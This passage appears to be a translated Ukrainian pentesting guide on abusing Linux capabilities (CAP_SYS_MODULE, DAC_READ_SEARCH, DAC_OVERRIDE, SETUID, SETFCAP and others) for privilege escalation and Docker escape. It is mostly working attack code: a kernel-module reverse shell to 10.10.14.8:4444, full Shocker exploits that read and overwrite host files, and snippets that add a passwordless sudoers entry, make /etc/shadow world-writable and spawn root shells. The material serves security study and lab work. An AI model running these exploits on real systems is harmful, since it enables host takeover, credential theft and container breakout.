2. Знайти **шелл-код** для цієї архітектури ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Знайти **програму** для **ін’єкції** **шелл-коду** в пам’ять процесу ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Змінити** **шелл-код** у програмі та **скомпілювати** її `gcc inject.c -o inject`
5. **Виконайте ін’єкцію** й отримайте **оболонку**: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** дає процесу змогу **завантажувати й вивантажувати модулі ядра (системні виклики `init_module(2)`, `finit_module(2)` та `delete_module(2)`)**, забезпечуючи прямий доступ до основних операцій ядра. Ця можливість становить серйозну загрозу безпеці, оскільки завантаження модуля може змінити поведінку ядра та обійти межі ізоляції.<sup>[[6]](#references)[[14]](#references)</sup>
У звичайному контейнері Linux із root-доступом це спрямовано на **спільне ядро хоста** , а отже є прямим виходом із контейнера. Ця можливість має бути активною в початковому просторі імен користувачів, оскільки завантаження модулів не підтримує простори імен. Середовище виконання з ядром у просторі користувача або ізоляцією на рівні віртуальної машини, як-от gVisor, Kata чи Hyper-V, змінює те, до якої межі ядра можна дістатися. Завантаження модулів усе ще можуть блокувати `modules_disabled`, блокування ядра, перевірка підписів, seccomp або LSM.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

У наведеному нижче прикладі бінарний файл **`python`** має цю можливість.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

За замовчуванням команда **`modprobe`** шукає списки залежностей і файли зіставлення в каталозі **`/lib/modules/$(uname -r)`**.\
Щоб скористатися цим, створімо фальшиву теку **lib/modules** :

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Потім **скомпілюйте модуль ядра (два приклади наведено нижче) і скопіюйте** його до цієї теки:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Нарешті, виконайте потрібний код Python, щоб завантажити цей модуль ядра:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Приклад 2 із бінарним файлом**

У наведеному нижче прикладі бінарний файл **`kmod`** має цю можливість.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Це означає, що команду **`insmod`** можна використати для завантаження модуля ядра. Скористайтеся прикладом нижче, щоб отримати **зворотну оболонку** , скориставшись цим привілеєм.

**Приклад із середовищем (вихід із Docker-контейнера)**

Перевірити, які можливості ввімкнено всередині контейнера Docker, можна за допомогою:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

У попередньому виводі видно, що можливість **SYS_MODULE** увімкнено.<sup>[[14]](#references)</sup>

**Створіть** **модуль ядра** , який запускатиме зворотну оболонку, а також **Makefile** для його **компіляції** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Перед кожним словом make у Makefile має бути **символ табуляції, а не пробіли**!

Виконайте `make`, щоб скомпілювати його.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Нарешті, запустіть `nc` в одній оболонці, а з іншої **завантажте модуль** — і ви отримаєте оболонку в процесі nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Код цього методу взято з лабораторної роботи «Abusing SYS_MODULE Capability» з** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Інший приклад цього методу можна знайти [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) дає процесу змогу **обходити перевірки дозволів на читання файлів, а також на читання й виконання каталогів**. Вона також дозволяє викликати `open_by_handle_at(2)`, який інтерпретує дійсний файловий дескриптор відносно дескриптора монтування файлової системи для тієї самої змонтованої файлової системи. Сама по собі ця можливість не відкриває автоматично доступ до всіх файлів поза простором імен монтування процесу. Для виходу за межі контейнера через файлові дескриптори потрібні також посилання на файлову систему хоста, дійсні або доступні для пошуку дескриптори, сумісна файлова система та схема зберігання даних, а також відсутність блокування з боку середовища виконання чи LSM. Історичний метод Docker «Shocker» продемонстрував таке поєднання в уразливих конфігураціях, як проаналізовано [тут](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Це означає, що можна обходити перевірки дозволів на читання файлів і читання/виконання каталогів**.<sup>[[14]](#references)</sup>

Для **власного виконуваного файла** з цією можливістю перевірте, які дані він зчитує та повертає викликачеві. Допоміжна програма для сканування файлів, яка приймає вказаний викликачем захищений шлях до файла та довжину префікса, а потім показує повний хеш цього префікса, може слугувати оракулом для читання файлів: відновивши перші `n-1` байтів, порівняйте хеші для кожного можливого наступного байта з хешем, який ця програма повертає для довжини `n`. Це не залежить від знаходження криптографічної колізії чи саме від MD5; потрібні повторні запити з вибраною довжиною та видимі детерміновані хеші. Хеш усього файла без можливості керувати префіксом не дає змоги застосувати той самий підхід. Переконайтеся, що викликач може виконати допоміжну програму, її файлові можливості стають активними, вибраний шлях доступний у просторі імен монтування, а поведінка введення/виведення справді відповідає описаній. Не запускайте невідому програму з підвищеними привілеями лише для перевірки цього під час пасивного збору інформації.

**Приклад із бінарним файлом**

Бінарний файл може читати файли, доступні в його просторах імен. Тож якщо файл, як-от `tar`, має цю можливість, він може прочитати файл shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Приклад із бінарним файлом 2**

У цьому випадку припустімо, що бінарний файл **`python`** має цю можливість. Щоб переглянути файли в кореневому каталозі, можна виконати:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

А щоб прочитати файл, можна виконати:

```python
print(open("/etc/shadow", "r").read())
```

**Приклад у середовищі (вихід із контейнера Docker)**

Перевірити ввімкнені можливості всередині контейнера Docker можна за допомогою `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

У попередньому виводі видно, що можливість **DAC_READ_SEARCH** увімкнена. Вона обходить перевірки DAC на читання й пошук та надає дозвіл на `open_by_handle_at(2)`; сама по собі вона не дає змоги налагоджувати процеси.<sup>[[14]](#references)</sup>

Дізнатися, як працює наведений експлойт, можна [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), але коротко: **CAP_DAC_READ_SEARCH** дає змогу переміщатися файловою системою без перевірок дозволів і надає дозвіл на `open_by_handle_at(2)`; це може відкрити доступ до файлів, відкритих іншими процесами, якщо відповідні простори імен і точки монтування доступні.<sup>[[13]](#references)[[14]](#references)</sup>

Оригінальний експлойт, який використовує ці дозволи для читання файлів із хоста, можна знайти тут: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); нижче наведено **модифіковану версію, яка дає змогу передати файл для читання першим аргументом і записати результат у файл**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> Експлойту потрібно знайти вказівник на об’єкт, змонтований на хості. В оригінальному експлойті використовувався файл /.dockerinit, а в цій модифікованій версії — /etc/hostname. Якщо експлойт не працює, можливо, потрібно вказати інший файл. Щоб знайти файл, змонтований на хості, виконайте команду mount:

![CAP SYS MODULE — CAP DAC READ SEARCH: експлойту потрібно знайти вказівник на об’єкт, змонтований на хості. В оригінальному експлойті використовувався файл /.dockerinit, а в цій модифікованій версії використовується...](<../../images/image (407) (1).png>)

**Код цієї техніки скопійовано з лабораторної роботи «Зловживання можливістю DAC_READ_SEARCH» із** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Ця можливість обходить перевірки дозволів на читання й запис файлів і більшість перевірок дозволу на виконання**; для виконання звичайного файлу все одно потрібен принаймні один встановлений біт виконання. Вона не обходить монтування лише для читання, незмінний стан або заборону з боку LSM.<sup>[[14]](#references)</sup>

Шукайте файли, які стають доступними для читання чи запису завдяки членству в привілейованій групі; корисні цілі залежать від власника файлу та бітів режиму доступу.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

У цьому прикладі vim має цю можливість, тож можна змінити будь-який файл, наприклад _passwd_, _sudoers_ або _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Приклад із бінарним файлом 2**

У цьому прикладі бінарний файл **`python`** матиме цю можливість. За допомогою Python можна перезаписати будь-який файл:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Приклад із середовищем + CAP_DAC_READ_SEARCH (вихід із контейнера Docker)**

`CAP_DAC_READ_SEARCH` надає дозвіл на `open_by_handle_at(2)`, але **не** обходить перевірки дозволів на запис. Запис через розіменований файловий дескриптор додатково вимагає дозволу на запис для ефективного UID/GID файлової системи процесу або за ACL, чи наявності `CAP_DAC_OVERRIDE`. Файлова система, на яку посилається хост, підтримка файлових дескрипторів, монтування з дозволом на запис, а також політики середовища виконання та LSM теж мають дозволяти цю операцію. Перевірте ефективні можливості та ідентичність; сама по собі жодна з можливостей не доводить, що ціль хоста доступна для запису. Див. [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) і [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Перш за все прочитайте попередній розділ про те, як [**зловживати можливістю DAC_READ_SEARCH для читання довільних файлів**](linux-capabilities.md#cap_dac_read_search) хоста, і **скомпілюйте** експлойт.\
У наведеному нижче історичному прикладі робиться спроба відкрити файл за його розв’язаним шляхом із прапорцем `O_RDWR`; вона успішна лише за дотримання попередніх умов файлової системи та прав на запис:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Щоб вибратися з контейнера Docker, можна **завантажити** з хоста файли `/etc/shadow` і `/etc/passwd`, **додати** до них **нового користувача**, а потім скористатися **`shocker_write`** , щоб перезаписати їх. Після цього **під’єднатися** через **ssh**.

**Код цієї техніки скопійовано з лабораторної роботи «Зловживання можливістю DAC_OVERRIDE» із** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Ця можливість дозволяє процесу змінювати власника файлів**.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

Припустімо, що бінарному файлу **`python`** надано цю можливість; можна змінити власника такого файлу, як **`shadow`**, а потім скористатися отриманим доступом, щоб змінити його, якщо це дозволяють інші права:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Або приклад із бінарним файлом **`ruby`** , якому надано цю можливість:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Ця можливість обходить перевірки власника для багатьох операцій із файлами, зокрема для зміни прав доступу**.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

Якщо python має цю можливість, можна змінити права доступу до файла shadow, **змінити пароль root** і підвищити привілеї:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Ця можливість дозволяє процесу змінювати свій ефективний ідентифікатор користувача відповідно до правил облікових даних і можливостей, які застосовує ядро**.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

Якщо python має цю **можливість**, нею можна дуже легко зловживати для підвищення привілеїв до рівня root:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Інший спосіб:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Для **власного** виконуваного файла з ефективною можливістю `CAP_SETUID` перевірте доступний шлях виконання коду, а не виходьте з припущення, що сама ця можливість надає оболонку. Текст, контрольований викликачем і переданий як *рядок формату* до [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html), може розкрити або змінити пам’ять процесу; корисний перехід привілеїв усе одно залежить від уразливого виклику, контрольованого вводу та подальшої дії після `setuid(0)`. Якщо ця дія запускає зовнішню допоміжну програму за назвою, перевірте ефективну ідентичність під час запуску, фактичне значення `PATH`, а також те, чи доступний для запису й обходу викликачем будь-який попередній каталог у шляху пошуку. Неактивна можливість файла, `no_new_privs`, фіксований шлях до довіреної допоміжної програми або недоступна гілка коду змінюють результат. Перегляньте бінарний файл або доступний вихідний код офлайн; під час звичайного переліку не запускайте підозрілу привілейовану допоміжну програму.

## CAP_SETGID

**Ця можливість дозволяє процесу змінювати свій ефективний ідентифікатор групи відповідно до правил облікових даних і можливостей, які застосовує ядро**.<sup>[[14]](#references)</sup>

Є багато файлів, які можна **перезаписати, щоб підвищити привілеї,** [**ідеї можна знайти тут**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Приклад із бінарним файлом**

У цьому випадку слід шукати цікаві файли, доступні для читання певній групі, адже ви можете видати себе за будь-яку групу:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Знайшовши файл, яким можна скористатися (прочитавши або змінивши його), щоб підвищити привілеї, ви можете **отримати оболонку, видаючи себе за потрібну групу** за допомогою:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

У цьому випадку було видано себе за групу shadow, тож можна прочитати файл `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Комбінований ланцюжок: CAP_SETGID + CAP_CHOWN

Якщо обидві можливості доступні в одному допоміжному засобі, можна скористатися таким практичним ланцюжком:

1. Змініть EGID на `shadow` (або іншу привілейовану групу).
2. Використайте `chown` для `/etc/shadow`, щоб установити свій UID, зберігши групу `shadow`.
3. Прочитайте цільовий хеш і зламайте його або перейдіть до наступного кроку.

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

Це дає змогу не отримувати повний доступ root безпосередньо, а для переходу до інших облікових записів часто достатньо повторного використання облікових даних.

Якщо встановлено **docker** , можна **видати себе за** **групу docker** і скористатися нею для взаємодії з [**сокетом docker** та підвищення привілеїв](#writable-docker-socket).

## CAP_SETFCAP

**Ця можливість дає процесу змогу встановлювати файлові можливості**.<sup>[[14]](#references)</sup>

**Приклад із бінарним файлом**

Якщо Python має цю **можливість**, нею дуже легко скористатися, щоб підвищити привілеї до рівня root:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> Новий набір файлових можливостей замінює попередній; якщо потім запустити допоміжний засіб лише з новими можливостями, він може втратити `CAP_SETFCAP`, потрібну для оновлення іншого файлу.<sup>[[14]](#references)[[25]](#references)</sup>

Отримавши [можливість SETUID](linux-capabilities.md#cap_setuid), перейдіть до відповідного розділу, щоб дізнатися, як підвищити привілеї.

**Приклад із середовищем (вихід із Docker)**

Документований набір можливостей Docker за замовчуванням містить **CAP_SETFCAP**, але фактичний набір залежить від конфігурації середовища виконання.<sup>[[19]](#references)</sup>
Перевірити можливості процесу можна за допомогою:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

Ця можливість дає змогу записувати файлові можливості, але сама по собі не надає їх поточному процесу й не обходить обмеження файлів, набору граничних можливостей і просторів імен, що діють під час виконання файлу.<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

Дозволені можливості файлу обмежуються набором граничних можливостей процесу, а біт ефективності файлу визначає, чи буде дозволений набір файлу підвищено до ефективного набору процесу. Саме тому додавання можливостей до файлу не означає, що всі запитані можливості автоматично можна буде використовувати під час виконання.<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) надає низку можливостей для виконання чутливих операцій, зокрема доступ до `/dev/mem`, `/dev/kmem` або `/proc/kcore`, зміну `mmap_min_addr`, доступ до системних викликів `ioperm(2)` і `iopl(2)`, а також виконання різних дискових команд. `FIBMAP ioctl(2)` також увімкнено завдяки цій можливості, що вже спричиняло проблеми в [минулому](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html). Згідно зі сторінкою довідки, це також дає власнику змогу виконувати низку специфічних для пристрою операцій з іншими пристроями.<sup>[[14]](#references)</sup>

Це може бути корисним для **підвищення привілеїв** і **виходу за межі Docker-контейнера**.<sup>[[14]](#references)</sup>

Сама по собі ця можливість не відкриває корисного інтерфейсу. Для виходу за межі контейнера також потрібні доступний пристрій або ресурс хоста, дозволи device-cgroup і файлової системи, а також метод, специфічний для обладнання та ядра. Суворі обмеження для `/dev/mem`, блокування ядра, віртуалізація, seccomp і політики LSM зазвичай усувають універсальні способи доступу. Спершу перевірте наявність цієї можливості та доступність ресурсу:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

Якщо `/dev/mem` є дозволеним інтерфейсом, у тимчасовому лабораторному середовищі можна продемонструвати розкриття пам’яті вузла через межі ізоляції, прочитавши й хешувавши діапазон, вибраний за картою обладнання цього середовища:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

